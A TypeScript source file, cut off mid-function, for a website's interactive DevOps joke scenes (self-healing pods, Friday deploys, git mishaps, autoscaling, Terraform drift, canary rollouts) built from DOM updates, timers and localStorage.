// Behaviour for the DevOps scenes. Loaded on demand by main.ts once the scene
// band has been fetched, so none of this costs anything on first paint.
const reduceMotion = matchMedia("(prefers-reduced-motion: reduce)").matches;

// Restart CSS animations on elements by removing and re-adding a class.
const restart = (els: Iterable<Element>, cls: string) => {
  const list = [...els];
  list.forEach((el) => el.classList.remove(cls));
  void (list[0] as HTMLElement | undefined)?.offsetWidth;
  list.forEach((el) => el.classList.add(cls));
};

/**
 * Choose one scene before the band is shown: the one named in ?scene= if it
 * exists, otherwise a random one, never the same one twice in a row.
 * Returns true when the requested scene was found.
 */
export function pickScene(root: HTMLElement, wanted?: string | null) {
  const scenes = [...root.querySelectorAll<HTMLElement>("[data-scene]")];
  let last = -1;
  try {
    last = Number(localStorage.getItem("scene") ?? -1);
  } catch {
    /* fine without storage */
  }
  const asked = wanted ? scenes.findIndex((s) => s.dataset.scene === wanted) : -1;
  let pick = asked >= 0 ? asked : Math.floor(Math.random() * scenes.length);
  if (asked < 0 && pick === last) pick = (pick + 1) % scenes.length;
  scenes.forEach((s, i) => s.toggleAttribute("data-active", i === pick));
  try {
    localStorage.setItem("scene", String(pick));
  } catch {
    /* fine without storage */
  }
  return asked >= 0;
}

/** Wire up every interactive scene inside the band. */
export function initScenes(scenesRoot: HTMLElement) {
  new IntersectionObserver(([e]) => scenesRoot.classList.toggle("is-visible", e.isIntersecting)).observe(
    scenesRoot,
  );

  const scenes = [...scenesRoot.querySelectorAll<HTMLElement>("[data-scene]")];
  const next = scenesRoot.querySelector<HTMLButtonElement>("[data-scene-next]");
  if (next) {
    next.hidden = false;
    next.addEventListener("click", () => {
      const i = scenes.findIndex((s) => s.hasAttribute("data-active"));
      const n = (i + 1) % scenes.length;
      scenes.forEach((s, k) => s.toggleAttribute("data-active", k === n));
      try {
        localStorage.setItem("scene", String(n));
      } catch {
        /* fine without storage */
      }
    });
  }

  // Copies a link that opens the band on the scene showing right now.
  const copy = scenesRoot.querySelector<HTMLButtonElement>("[data-scene-copy]");
  if (copy && navigator.clipboard) {
    copy.hidden = false;
    let reset = 0;
    copy.addEventListener("click", async () => {
      const id = scenes.find((s) => s.hasAttribute("data-active"))?.dataset.scene;
      if (!id) return;
      try {
        await navigator.clipboard.writeText(`${location.origin}/?scene=${id}`);
        copy.textContent = "link copied ✓";
      } catch {
        copy.textContent = "couldn't copy";
      }
      clearTimeout(reset);
      reset = window.setTimeout(() => (copy.textContent = "copy link"), 1800);
    });
  }

  const timers = new Map<string, number[]>();
  const later = (key: string, ms: number, fn: () => void) => {
    const list = timers.get(key) ?? [];
    list.push(window.setTimeout(fn, ms));
    timers.set(key, list);
  };

  /* 1. Pods: click one to kill it; the ReplicaSet brings it back. */
  const podScene = scenesRoot.querySelector<HTMLElement>('[data-scene="pods"]');
  if (podScene) {
    const pods = [...podScene.querySelectorAll<HTMLElement>(".pod")];
    const status = podScene.querySelector<HTMLElement>("[data-pods-status]")!;
    const kills = podScene.querySelector<HTMLElement>("[data-pods-kills]")!;
    let killed = 0;
    const updateStatus = () => {
      const up = pods.filter((p) => p.dataset.phase === "alive").length;
      status.textContent = up === pods.length ? "replicas 3/3 Running" : `replicas ${up}/3, self-healing…`;
    };
    pods.forEach((pod, i) => {
      const btn = pod.querySelector<HTMLButtonElement>("[data-pod]")!;
      const name = pod.querySelector<HTMLElement>("[data-pod-name]")!;
      btn.addEventListener("click", () => {
        if (pod.dataset.phase !== "alive") return;
        pod.classList.remove("is-born");
        pod.dataset.phase = "dead";
        btn.disabled = true;
        kills.textContent = String(++killed);
        updateStatus();
        later(`pod${i}`, 1300, () => (pod.dataset.phase = "pending"));
        later(`pod${i}`, 2300, () => {
          const fresh = `web-${Math.random().toString(16).slice(2, 7)}`;
          name.textContent = fresh;
          btn.setAttribute("aria-label", `Kill pod ${fresh}`);
          pod.dataset.phase = "alive";
          restart([pod], "is-born");
          btn.disabled = false;
          updateStatus();
        });
      });
    });
  }

  /* 2. Deploy on Friday: fire, rollback, weekend saved. */
  const friday = scenesRoot.querySelector<HTMLElement>('[data-scene="friday"]');
  if (friday) {
    const btn = friday.querySelector<HTMLButtonElement>("[data-friday-deploy]")!;
    const hint = friday.querySelector<HTMLElement>("[data-friday-hint]")!;
    let survived = 0;
    btn.addEventListener("click", () => {
      if (friday.dataset.phase !== "idle") return;
      btn.disabled = true;
      friday.dataset.phase = "fire";
      later("friday", 2600, () => (friday.dataset.phase = "rollback"));
      later("friday", 4200, () => (friday.dataset.phase = "saved"));
      later("friday", 6800, () => {
        friday.dataset.phase = "idle";
        btn.disabled = false;
        btn.textContent = "Deploy again?";
        hint.textContent = `deploys survived: ${++survived}`;
      });
    });
  }

  /* 3. Whale: each click loads a container; the sixth topples the stack. */
  const whaleScene = scenesRoot.querySelector<HTMLElement>('[data-scene="whale"]');
  if (whaleScene) {
    const whale = whaleScene.querySelector<HTMLButtonElement>("[data-whale]")!;
    const boxes = [...whaleScene.querySelectorAll<SVGGElement>("[data-box]")];
    const stack = whaleScene.querySelector<SVGGElement>("[data-whale-stack]")!;
    const spout = whaleScene.querySelector<SVGGElement>("[data-whale-spout]")!;
    const status = whaleScene.querySelector<HTMLElement>("[data-whale-status]")!;
    const note = whaleScene.querySelector<HTMLElement>("[data-whale-note]")!;
    let count = 2;
    let toppling = false;
    const show = () => {
      boxes.forEach((b, i) => (b.style.display = i < count ? "" : "none"));
      status.textContent = `containers ${count}/5`;
      note.textContent = count >= 5 ? "At capacity. One more?" : "docker run: the whale carries whatever you load.";
    };
    whale.addEventListener("click", () => {
      if (toppling) return;
      restart([spout], "is-now");
      if (count < 5) {
        count++;
        show();
        return;
      }
      toppling = true;
      status.textContent = "CrashLoopBackOff";
      note.textContent = "Too many containers. Restarting with one.";
      restart([stack], "is-toppled");
      later("whale", 1300, () => {
        stack.classList.remove("is-toppled");
        count = 1;
        toppling = false;
        show();
      });
    });
  }

  /* 6. git push --force, then git reflog. */
  const force = scenesRoot.querySelector<HTMLElement>('[data-scene="force"]');
  if (force) {
    const btn = force.querySelector<HTMLButtonElement>("[data-force-btn]")!;
    const status = force.querySelector<HTMLElement>("[data-force-status]")!;
    const hint = force.querySelector<HTMLElement>("[data-force-hint]")!;
    const block = force.querySelector<HTMLElement>(".force-block")!;
    btn.addEventListener("click", () => {
      btn.disabled = true;
      if (force.dataset.phase === "calm") {
        force.dataset.phase = "forced";
        restart([block], "is-shoving");
        status.textContent = "Everything up-to-date. It wasn't.";
        later("force", 900, () => {
          btn.textContent = "git reflog";
          hint.textContent = "undo, quietly";
          btn.disabled = false;
        });
      } else {
        force.dataset.phase = "restored";
        status.textContent = "reflog: 4 commits restored";
        hint.textContent = "apologised in #devops";
        later("force", 1400, () => {
          force.dataset.phase = "calm";
          status.textContent = "main: 4 commits from teammates";
          btn.textContent = "git push --force";
          hint.textContent = "what could go wrong, part two";
          btn.disabled = false;
        });
      }
    });
  }

  /* 7. Coffee: click the mug to refill and restart the slow drain. */
  const coffee = scenesRoot.querySelector<HTMLElement>('[data-scene="coffee"]');
  if (coffee) {
    const mug = coffee.querySelector<HTMLButtonElement>("[data-mug]")!;
    const pour = coffee.querySelector<SVGGElement>(".pour")!;
    const brewing = [...coffee.querySelectorAll(".brew")];
    mug.addEventListener("click", () => {
      restart(brewing, "brew");
      restart([pour], "is-pouring");
    });
  }

  /* 8. Works on my machine: ship it in a container. */
  const machine = scenesRoot.querySelector<HTMLElement>('[data-scene="machine"]');
  if (machine) {
    const btn = machine.querySelector<HTMLButtonElement>("[data-machine-btn]")!;
    const status = machine.querySelector<HTMLElement>("[data-machine-status]")!;
    const hint = machine.querySelector<HTMLElement>("[data-machine-hint]")!;
    btn.addEventListener("click", () => {
      btn.disabled = true;
      machine.dataset.phase = "shipping";
      status.textContent = "docker build && docker push…";
      later("machine", 1200, () => {
        machine.dataset.phase = "fixed";
        status.textContent = "prod: works. same container.";
        hint.textContent = "the machine was the problem all along";
      });
      later("machine", 5200, () => {
        machine.dataset.phase = "broken";
        status.textContent = "laptop: works. prod: 500.";
        hint.textContent = "someone edited prod by hand again";
        btn.textContent = "Ship it again";
        btn.disabled = false;
      });
    });
  }

  /* 9. Rubber duck: every click, a better question than yours. */
  const duckScene = scenesRoot.querySelector<HTMLElement>('[data-scene="duck"]');
  if (duckScene) {
    const duck = duckScene.querySelector<HTMLButtonElement>("[data-duck]")!;
    const bubble = duckScene.querySelector<HTMLElement>("[data-duck-bubble]")!;
    const count = duckScene.querySelector<HTMLElement>("[data-duck-count]")!;
    const questions = [
      "Quack. Is it DNS?",
      "Quack. What do the logs actually say?",
      "Quack. Did you try turning it off and on again?",
      "Quack. Is the env var set where it runs?",
      "Quack. Did you push to the right branch?",
      "Quack. Is the pod even running?",
      "Quack. Have you checked the YAML indentation?",
      "Quack. Could it be cached?",
      "Quack. What changed since it last worked?",
      "Quack. Did you read the error, all of it?",
    ];
    let asked = 0;
    let last = -1;
    duck.addEventListener("click", () => {
      let i = Math.floor(Math.random() * questions.length);
      if (i === last) i = (i + 1) % questions.length;
      last = i;
      bubble.textContent = questions[i];
      count.textContent = String(++asked);
      restart([duck], "is-quack");
      restart([bubble], "is-new");
    });
  }

  /* 10. 3 AM on-call: tap the buzzing phone to acknowledge. */
  const pager = scenesRoot.querySelector<HTMLElement>('[data-scene="pager"]');
  if (pager) {
    const phone = pager.querySelector<HTMLButtonElement>("[data-pager]")!;
    const status = pager.querySelector<HTMLElement>("[data-pager-status]")!;
    const card = pager.querySelector<HTMLElement>("[data-pager-card]")!;
    const note = pager.querySelector<HTMLElement>("[data-pager-note]")!;
    let acks = 0;
    phone.addEventListener("click", () => {
      if (pager.dataset.phase === "awake") return;
      pager.dataset.phase = "awake";
      acks++;
      status.textContent = "ack'd. a certificate expired 2 minutes ago.";
      card.textContent = "acknowledged: cluster unreachable";
      note.textContent = `Pages acknowledged at 3 AM: ${acks}`;
      later("pager", 4000, () => {
        pager.dataset.phase = "asleep";
        status.textContent = "on-call. asleep.";
        card.textContent = "PagerDuty: cluster unreachable. all pods healthy.";
      });
    });
  }

  /* 11. YAML: one space breaks it; fix it and another line breaks. */
  const yaml = scenesRoot.querySelector<HTMLElement>('[data-scene="yaml"]');
  if (yaml) {
    const btn = yaml.querySelector<HTMLButtonElement>("[data-yaml-btn]")!;
    const status = yaml.querySelector<HTMLElement>("[data-yaml-status]")!;
    const hint = yaml.querySelector<HTMLElement>("[data-yaml-hint]")!;
    const lines = [...yaml.querySelectorAll<HTMLElement>("[data-yaml-line]")];
    btn.addEventListener("click", () => {
      btn.disabled = true;
      yaml.dataset.phase = "fixed";
      status.textContent = "deployment.apps/web configured";
      hint.textContent = "it deployed. for now.";
      later("yaml", 3200, () => {
        const bad = lines.findIndex((l) => l.classList.contains("y-bad"));
        lines[bad]?.classList.remove("y-bad");
        let n = Math.floor(Math.random() * lines.length);
        if (n === bad) n = (n + 1) % lines.length;
        lines[n].classList.add("y-bad");
        yaml.dataset.phase = "broken";
        status.textContent = "error: mapping values are not allowed here";
        hint.textContent = "someone touched it again";
        btn.disabled = false;
      });
    });
  }

  /* 12. Load balancer: round-robin requests; click a server to take it down. */
  const lb = scenesRoot.querySelector<HTMLElement>('[data-scene="lb"]');
  if (lb) {
    const stage = lb.querySelector<HTMLElement>("[data-lb-stage]")!;
    const servers = [...lb.querySelectorAll<HTMLButtonElement>("[data-lb-server]")];
    const status = lb.querySelector<HTMLElement>("[data-lb-status]")!;
    const served = lb.querySelector<HTMLElement>("[data-lb-served]")!;
    const centres = [18, 56, 94];
    let next = 0;
    let total = 0;

    const healthy = () => servers.filter((s) => !s.hasAttribute("data-down"));
    const updateStatus = () => {
      const up = healthy().length;
      status.textContent =
        up === 3 ? "3/3 healthy" : up === 0 ? "0/3 healthy. it's a holiday." : `${up}/3 healthy, rerouting`;
    };

    servers.forEach((server, i) =>
      server.addEventListener("click", () => {
        if (server.hasAttribute("data-down")) return;
        server.setAttribute("data-down", "");
        server.setAttribute("aria-label", `Server ${i + 1} is down`);
        updateStatus();
        later(`lb${i}`, 6000, () => {
          server.removeAttribute("data-down");
          server.setAttribute("aria-label", `Take server ${i + 1} down`);
          updateStatus();
        });
      }),
    );

    window.setInterval(() => {
      if (reduceMotion || !lb.hasAttribute("data-active") || !scenesRoot.classList.contains("is-visible")) return;
      const up = healthy();
      if (!up.length) return;
      let target = servers[next % 3];
      for (let k = 0; k < 3 && target.hasAttribute("data-down"); k++) target = servers[++next % 3];
      next++;
      const index = servers.indexOf(target);
      const dot = document.createElement("span");
      dot.className = "lb-dot";
      dot.style.setProperty("--ty", `${centres[index]}px`);
      stage.append(dot);
      dot.addEventListener("animationend", () => {
        dot.remove();
        served.textContent = String(++total);
        target.classList.add("is-hit");
        window.setTimeout(() => target.classList.remove("is-hit"), 140);
      });
    }, 420);
  }

  /* 13. Flaky test: re-run until green. */
  const flaky = scenesRoot.querySelector<HTMLElement>('[data-scene="flaky"]');
  if (flaky) {
    const btn = flaky.querySelector<HTMLButtonElement>("[data-flaky-btn]")!;
    const status = flaky.querySelector<HTMLElement>("[data-flaky-status]")!;
    const runs = flaky.querySelector<HTMLElement>("[data-flaky-runs]")!;
    const hint = flaky.querySelector<HTMLElement>("[data-flaky-hint]")!;
    let count = 0;
    btn.addEventListener("click", () => {
      btn.disabled = true;
      flaky.dataset.result = "running";
      status.textContent = "CI: running…";
      runs.textContent = String(++count);
      later("flaky", 1200, () => {
        const pass = Math.random() < 0.45;
        flaky.dataset.result = pass ? "pass" : "fail";
        status.textContent = pass ? "CI: 242 passed. ship it before it notices." : "CI: 241 passed, 1 failed";
        hint.textContent = pass ? `green after ${count} re-run${count === 1 ? "" : "s"}` : "retrying is a strategy";
        btn.disabled = false;
      });
    });
  }

  /* 14. Autoscaling: post on Hacker News, watch the HPA scale out and back. */
  const hpa = scenesRoot.querySelector<HTMLElement>('[data-scene="hpa"]');
  if (hpa) {
    const btn = hpa.querySelector<HTMLButtonElement>("[data-hpa-btn]")!;
    const status = hpa.querySelector<HTMLElement>("[data-hpa-status]")!;
    const hint = hpa.querySelector<HTMLElement>("[data-hpa-hint]")!;
    const box = hpa.querySelector<HTMLElement>("[data-hpa-pods]")!;
    const POD =
      '<svg viewBox="0 0 26 24" width="26" height="24" aria-hidden="true"><rect x="2" y="2" width="22" height="20" rx="7" fill="var(--bg)" stroke="currentColor" stroke-width="2"></rect><circle cx="9.5" cy="11" r="1.8" fill="currentColor"></circle><circle cx="16.5" cy="11" r="1.8" fill="currentColor"></circle></svg>';
    const cpu = [0, 0, 180, 140, 112, 95, 82, 74, 68];
    const setPods = (n: number) => {
      while (box.children.length < n) {
        const pod = document.createElement("span");
        pod.className = "mini-pod";
        pod.innerHTML = POD;
        box.append(pod);
      }
      while (box.children.length > n) box.lastElementChild?.remove();
    };
    setPods(2);
    btn.addEventListener("click", () => {
      btn.disabled = true;
      hpa.dataset.phase = "spike";
      status.textContent = "pods 2, cpu 180%";
      hint.textContent = "front page. oh no. oh yes.";
      for (let n = 3; n <= 8; n++) {
        later("hpa", (n - 2) * 380, () => {
          setPods(n);
          status.textContent = `pods ${n}, cpu ${cpu[n]}%`;
        });
      }
      later("hpa", 4800, () => {
        hpa.dataset.phase = "calm";
        hint.textContent = "traffic gone. scaling in…";
      });
      for (let n = 7; n >= 2; n--) {
        later("hpa", 4800 + (8 - n) * 420, () => {
          setPods(n);
          status.textContent = `pods ${n}, cpu ${Math.round(35 + (n - 2) * 3)}%`;
        });
      }
      later("hpa", 4800 + 6 * 420 + 200, () => {
        status.textContent = "pods 2, cpu 35%";
        hint.textContent = "scaled back to 2. the bill survived.";
        btn.textContent = "Post it again";
        btn.disabled = false;
      });
    });
  }

  /* 15. Cloud bill: it only goes up, until someone turns dev off. */
  const bill = scenesRoot.querySelector<HTMLElement>('[data-scene="bill"]');
  if (bill) {
    const btn = bill.querySelector<HTMLButtonElement>("[data-bill-btn]")!;
    const totalEl = bill.querySelector<HTMLElement>("[data-bill-total]")!;
    const hint = bill.querySelector<HTMLElement>("[data-bill-hint]")!;
    const burn = bill.querySelector<HTMLElement>("[data-bill-burn]")!;
    let total = 1204.17;
    let rate = 0.42;
    const money = (n: number) => n.toFixed(2);
    window.setInterval(() => {
      if (!bill.hasAttribute("data-active") || !scenesRoot.classList.contains("is-visible")) return;
      total += rate * (0.6 + Math.random() * 0.8);
      totalEl.textContent = money(total);
    }, 400);
    btn.addEventListener("click", () => {
      btn.disabled = true;
      const saved = total * 0.38;
      total -= saved;
      rate = 0.18;
      totalEl.textContent = money(total);
      burn.textContent = "$0.18 per minute";
      hint.textContent = `saved $${money(saved)}. pizza for the team.`;
      later("bill", 4200, () => {
        total += 480;
        rate = 0.42;
        totalEl.textContent = money(total);
        burn.textContent = "$0.42 per minute";
        hint.textContent = "someone left a GPU running. again.";
        btn.disabled = false;
      });
    });
  }

  /* 16. git blame, git log, git revert. */
  const blame = scenesRoot.querySelector<HTMLElement>('[data-scene="blame"]');
  if (blame) {
    const btn = blame.querySelector<HTMLButtonElement>("[data-blame-btn]")!;
    const status = blame.querySelector<HTMLElement>("[data-blame-status]")!;
    const hint = blame.querySelector<HTMLElement>("[data-blame-hint]")!;
    const note = blame.querySelector<HTMLElement>("[data-blame-note]")!;
    const steps = [
      { status: "who wrote this?", note: "you, 3 years ago", hint: "find out who did this", next: "git blame" },
      { status: "the culprit has been found", note: "you, 3 years ago", hint: "it was you", next: "git log -1" },
      { status: 'commit message: "temporary fix"', note: "temporary fix, 3 years ago", hint: "nothing is more permanent", next: "git revert" },
      { status: "reverted. the race condition is back.", note: "reverted just now", hint: "put it back. quietly.", next: "start over" },
    ];
    btn.addEventListener("click", () => {
      const step = (Number(blame.dataset.step) + 1) % steps.length;
      blame.dataset.step = String(step);
      status.textContent = steps[step].status;
      note.textContent = steps[step].note;
      hint.textContent = steps[step].hint;
      btn.textContent = steps[step].next;
    });
  }

  /* 17. Merge conflict: current, incoming, or (worst) both. */
  const conflict = scenesRoot.querySelector<HTMLElement>('[data-scene="conflict"]');
  if (conflict) {
    const btn = conflict.querySelector<HTMLButtonElement>("[data-conflict-btn]")!;
    const status = conflict.querySelector<HTMLElement>("[data-conflict-status]")!;
    const hint = conflict.querySelector<HTMLElement>("[data-conflict-hint]")!;
    const states = [
      { choice: "none", status: "CONFLICT: merge conflict in values.yaml", hint: "pick a side", next: "Accept current" },
      { choice: "current", status: "resolved. marketing is sad.", hint: "3 replicas for Black Friday", next: "Accept incoming" },
      { choice: "incoming", status: "resolved. finance is sad.", hint: "30 replicas, every day", next: "Accept both" },
      { choice: "both", status: "YAML is valid. the cluster is confused.", hint: "duplicate key, last one wins", next: "Undo merge" },
    ];
    let i = 0;
    btn.addEventListener("click", () => {
      i = (i + 1) % states.length;
      conflict.dataset.choice = states[i].choice;
      status.textContent = states[i].status;
      hint.textContent = states[i].hint;
      btn.textContent = states[i].next;
    });
  }

  /* 18. Schrödinger's backup: open the box to find out. */
  const backup = scenesRoot.querySelector<HTMLElement>('[data-scene="backup"]');
  if (backup) {
    const btn = backup.querySelector<HTMLButtonElement>("[data-backup-btn]")!;
    const status = backup.querySelector<HTMLElement>("[data-backup-status]")!;
    const count = backup.querySelector<HTMLElement>("[data-backup-count]")!;
    const hint = backup.querySelector<HTMLElement>("[data-backup-hint]")!;
    let tested = 0;
    btn.addEventListener("click", () => {
      btn.disabled = true;
      const alive = Math.random() < 0.55;
      backup.dataset.phase = alive ? "alive" : "empty";
      count.textContent = String(++tested);
      status.textContent = alive ? "restored 1,204 rows. the cat is fine." : "backup.tar.gz is 0 bytes.";
      hint.textContent = alive ? "test it again next month. promise." : "it has been for months.";
      later("backup", 3600, () => {
        backup.dataset.phase = "closed";
        status.textContent = "last backup: 03:00. status: unknown.";
        hint.textContent = "a backup you never restored is a rumour";
        btn.disabled = false;
      });
    });
  }

  /* 19. Tech-debt Jenga: every feature pulls a block. */
  const jenga = scenesRoot.querySelector<HTMLElement>('[data-scene="jenga"]');
  if (jenga) {
    const btn = jenga.querySelector<HTMLButtonElement>("[data-jenga-btn]")!;
    const tower = jenga.querySelector<HTMLElement>("[data-jenga-tower]")!;
    const blocks = [...jenga.querySelectorAll<HTMLElement>("[data-jb]")];
    const status = jenga.querySelector<HTMLElement>("[data-jenga-status]")!;
    const count = jenga.querySelector<HTMLElement>("[data-jenga-count]")!;
    const hint = jenga.querySelector<HTMLElement>("[data-jenga-hint]")!;
    let shipped = 0;
    let missing = 0;
    const reset = () => {
      tower.classList.remove("is-fallen", "is-wobbly", "is-very-wobbly");
      blocks.forEach((b) => b.removeAttribute("data-gone"));
      missing = 0;
      status.textContent = "tech debt: 0 blocks missing";
      hint.textContent = "rewritten. clean slate. for now.";
      btn.disabled = false;
    };
    btn.addEventListener("click", () => {
      count.textContent = String(++shipped);
      // Pull a block from the lower rows (never the top one), one per click.
      const candidates = blocks.slice(0, blocks.length - 3).filter((b) => !b.hasAttribute("data-gone"));
      const pick = candidates[Math.floor(Math.random() * candidates.length)];
      pick?.setAttribute("data-gone", "");
      missing++;
      status.textContent = `tech debt: ${missing} block${missing === 1 ? "" : "s"} missing`;
      tower.classList.toggle("is-wobbly", missing >= 2 && missing < 4);
      tower.classList.toggle("is-very-wobbly", missing >= 4);
      hint.textContent = missing >= 4 ? "one more? surely it holds" : "just one more, it'll be fine";
      if (missing >= 5) {
        btn.disabled = true;
        blocks.forEach((b) => {
          b.style.setProperty("--fx", `${Math.round((Math.random() - 0.5) * 180)}px`);
          b.style.setProperty("--fy", `${Math.round(10 + Math.random() * 30)}px`);
          b.style.setProperty("--fr", `${Math.round((Math.random() - 0.5) * 300)}deg`);
        });
        tower.classList.remove("is-wobbly", "is-very-wobbly");
        tower.classList.add("is-fallen");
        status.textContent = "collapsed. time for a rewrite.";
        hint.textContent = "in Rust, probably";
        later("jenga", 2600, reset);
      }
    });
  }

  /* 20. Terraform drift: apply snaps resources back, then they wander again. */
  const drift = scenesRoot.querySelector<HTMLElement>('[data-scene="drift"]');
  if (drift) {
    const btn = drift.querySelector<HTMLButtonElement>("[data-drift-btn]")!;
    const status = drift.querySelector<HTMLElement>("[data-drift-status]")!;
    const hint = drift.querySelector<HTMLElement>("[data-drift-hint]")!;
    const res = [...drift.querySelectorAll<HTMLElement>("[data-res]")];
    btn.addEventListener("click", () => {
      btn.disabled = true;
      res.forEach((r) => {
        // Freeze where it drifted to, then spring back to the desired state.
        r.style.transform = getComputedStyle(r).transform;
        r.classList.remove("drifting");
        void r.offsetWidth;
        r.style.transition = "transform 650ms cubic-bezier(0.2, 1.4, 0.4, 1)";
        r.style.transform = "none";
      });
      status.textContent = "Apply complete! 0 added, 4 changed, 0 destroyed.";
      hint.textContent = "state matches code. enjoy it.";
      later("drift", 3200, () => {
        res.forEach((r) => {
          r.style.transition = "";
          r.style.transform = "";
          restart([r], "drifting");
        });
        status.textContent = "terraform plan: drift detected";
        hint.textContent = "someone clicked in the console. again.";
        btn.disabled = false;
      });
    });
  }

  /* 21. node_modules: every install feeds the black hole. */
  const holeScene = scenesRoot.querySelector<HTMLElement>('[data-scene="hole"]');
  if (holeScene) {
    const btn = holeScene.querySelector<HTMLButtonElement>("[data-hole-btn]")!;
    const wrap = holeScene.querySelector<HTMLElement>(".hole-wrap")!;
    const status = holeScene.querySelector<HTMLElement>("[data-hole-status]")!;
    const count = holeScene.querySelector<HTMLElement>("[data-hole-count]")!;
    const hint = holeScene.querySelector<HTMLElement>("[data-hole-hint]")!;
    const sizes = ["214 MB", "492 MB", "1.1 GB", "2.6 GB", "6.0 GB", "∞"];
    const hints = ["just one small package", "it needed 312 friends", "is-even depends on is-odd", "heavier than the sun", "the event horizon"];
    let installs = 0;
    btn.addEventListener("click", () => {
      installs++;
      count.textContent = String(installs);
      const size = Math.min(installs + 1, 6);
      holeScene.dataset.size = String(size);
      status.textContent = `node_modules: ${sizes[size - 1]}`;
      restart([wrap], "is-sucking");
      if (size < 6) {
        hint.textContent = hints[size - 1];
        return;
      }
      btn.disabled = true;
      status.textContent = "node_modules has swallowed my-app";
      hint.textContent = "rm -rf node_modules && npm install";
      later("hole", 3200, () => {
        holeScene.dataset.size = "1";
        installs = 0;
        count.textContent = "0";
        status.textContent = "node_modules: 214 MB";
        hint.textContent = "just one small package";
        btn.disabled = false;
      });
    });
  }

  /* 22. Release rocket: countdown, checks, launch (or abort). */
  const rocket = scenesRoot.querySelector<HTMLElement>('[data-scene="rocket"]');
  if (rocket) {
    const btn = rocket.querySelector<HTMLButtonElement>("[data-rocket-btn]")!;
    const status = rocket.querySelector<HTMLElement>("[data-rocket-status]")!;
    const counter = rocket.querySelector<HTMLElement>("[data-rocket-count]")!;
    const hint = rocket.querySelector<HTMLElement>("[data-rocket-hint]")!;
    const checks = [...rocket.querySelectorAll<HTMLElement>("[data-check]")];
    let version = 1;
    btn.addEventListener("click", () => {
      btn.disabled = true;
      const abortAt = Math.random() < 0.3 ? 3 : -1;
      rocket.dataset.phase = "count";
      status.textContent = `v2.4.${version}: counting down`;
      checks.forEach((c) => c.classList.remove("is-ok", "is-bad"));
      for (let i = 0; i < 4; i++) {
        later("rocket", (i + 1) * 450, () => {
          counter.textContent = `T-${4 - i}`;
          if (i === abortAt) {
            checks[i].classList.add("is-bad");
            rocket.dataset.phase = "abort";
            status.textContent = "ABORT: snapshot test failed";
            hint.textContent = "update the snapshot? no.";
            return;
          }
          if (rocket.dataset.phase === "abort") return;
          checks[i].classList.add("is-ok");
        });
      }
      later("rocket", 5 * 450, () => {
        if (rocket.dataset.phase === "abort") return;
        counter.textContent = "T-0";
        rocket.dataset.phase = "launch";
        status.textContent = `released. v2.4.${version} is in orbit.`;
        hint.textContent = "go for launch";
      });
      later("rocket", 5 * 450 + 2600, () => {
        if (rocket.dataset.phase === "launch") version++;
        rocket.dataset.phase = "pad";
        counter.textContent = "T-5";
        status.textContent = `v2.4.${version} on the pad`;
        hint.textContent = "go for launch?";
        checks.forEach((c) => c.classList.remove("is-ok", "is-bad"));
        btn.disabled = false;
      });
    });
  }

  /* 23. Argo CD self-heal: a hand edit, reverted to what git says. */
  const argo = scenesRoot.querySelector<HTMLElement>('[data-scene="argo"]');
  if (argo) {
    const btn = argo.querySelector<HTMLButtonElement>("[data-argo-btn]")!;
    const status = argo.querySelector<HTMLElement>("[data-argo-status]")!;
    const hint = argo.querySelector<HTMLElement>("[data-argo-hint]")!;
    btn.addEventListener("click", () => {
      btn.disabled = true;
      argo.dataset.phase = "drift";
      status.textContent = "app/web: OutOfSync. replicas 3 → 5, not in git";
      hint.textContent = "drift detected";
      later("argo", 1700, () => {
        argo.dataset.phase = "heal";
        status.textContent = "self-heal: syncing back to git…";
      });
      later("argo", 3200, () => {
        argo.dataset.phase = "synced";
        status.textContent = "app/web: Synced, Healthy";
        hint.textContent = "git is the source of truth. your edit lasted 3 seconds.";
        btn.disabled = false;
      });
    });
  }

  /* 24. Argo Rollouts canary: 20%, 50%, 100%, unless analysis says no. */
  const canary = scenesRoot.querySelector<HTMLElement>('[data-scene="canary"]');
  if (canary) {
    const btn = canary.querySelector<HTMLButtonElement>("[data-canary-btn]")!;
    const status = canary.querySelector<HTMLElement>("[data-canary-status]")!;
    const hint = canary.querySelector<HTMLElement>("[data-canary-hint]")!;
    const marks = [...canary.querySelectorAll<HTMLElement>("[data-step-mark]")];
    const setWeight = (w: number) => canary.style.setProperty("--w", `${w}%`);
    const reset = () => {
      canary.dataset.phase = "idle";
      setWeight(0);
      marks.forEach((m) => m.classList.remove("is-ok", "is-bad"));
      status.textContent = "stable v1: 100% of traffic";
      btn.disabled = false;
    };
    btn.addEventListener("click", () => {
      btn.disabled = true;
      const failAt = Math.random() < 0.3 ? 1 : -1;
      canary.dataset.phase = "rolling";
      [20, 50, 100].forEach((w, i) => {
        later("canary", i * 1500, () => {
          if (canary.dataset.phase === "failed") return;
          setWeight(w);
          status.textContent = `canary v2: ${w}% of traffic`;
          hint.textContent = "running analysis…";
        });
        later("canary", i * 1500 + 900, () => {
          if (canary.dataset.phase === "failed") return;
          if (i === failAt) {
            marks[i].classList.add("is-bad");
            canary.dataset.phase = "failed";
            setWeight(0);
            status.textContent = "analysis failed. rolled back to v1.";
            hint.textContent = "the canary did its job";
            later("canary", 3200, reset);
            return;
          }
          marks[i].classList.add("is-ok");
          if (w === 100) {
            status.textContent = "promoted. v2 is stable.";
            hint.textContent = "no canaries were harmed";
            later("canary", 2600, reset);
          }
        });
      });
    });
  }

  /* 25. kube-scheduler: place pods, skip the taint, autoscale when full. */
  const sched = scenesRoot.querySelector<HTMLElement>('[data-scene="sched"]');
  if (sched) {
    const stage = sched.querySelector<HTMLElement>("[data-sched-stage]")!;
    const btn = sched.querySelector<HTMLButtonElement>("[data-sched-btn]")!;
    const status = sched.querySelector<HTMLElement>("[data-sched-status]")!;
    const count = sched.querySelector<HTMLElement>("[data-sched-count]")!;
    const hint = sched.querySelector<HTMLElement>("[data-sched-hint]")!;
    const pending = sched.querySelector<HTMLElement>("[data-pending]")!;
    const spare = sched.querySelector<HTMLElement>('[data-knode="spare"]')!;
    const okSlots = [...sched.querySelectorAll<HTMLElement>('[data-knode="ok"] [data-slot]')];
    const spareSlots = [...spare.querySelectorAll<HTMLElement>("[data-slot]")];
    const POD =
      '<svg viewBox="0 0 26 24" width="22" height="20" aria-hidden="true"><rect x="2" y="2" width="22" height="20" rx="7" fill="var(--bg)" stroke="currentColor" stroke-width="2"></rect><circle cx="9.5" cy="11" r="1.8" fill="currentColor"></circle><circle cx="16.5" cy="11" r="1.8" fill="currentColor"></circle></svg>';
    let placed = 0;

    const place = (slot: HTMLElement, done: () => void) => {
      const s = stage.getBoundingClientRect();
      const from = pending.getBoundingClientRect();
      const to = slot.getBoundingClientRect();
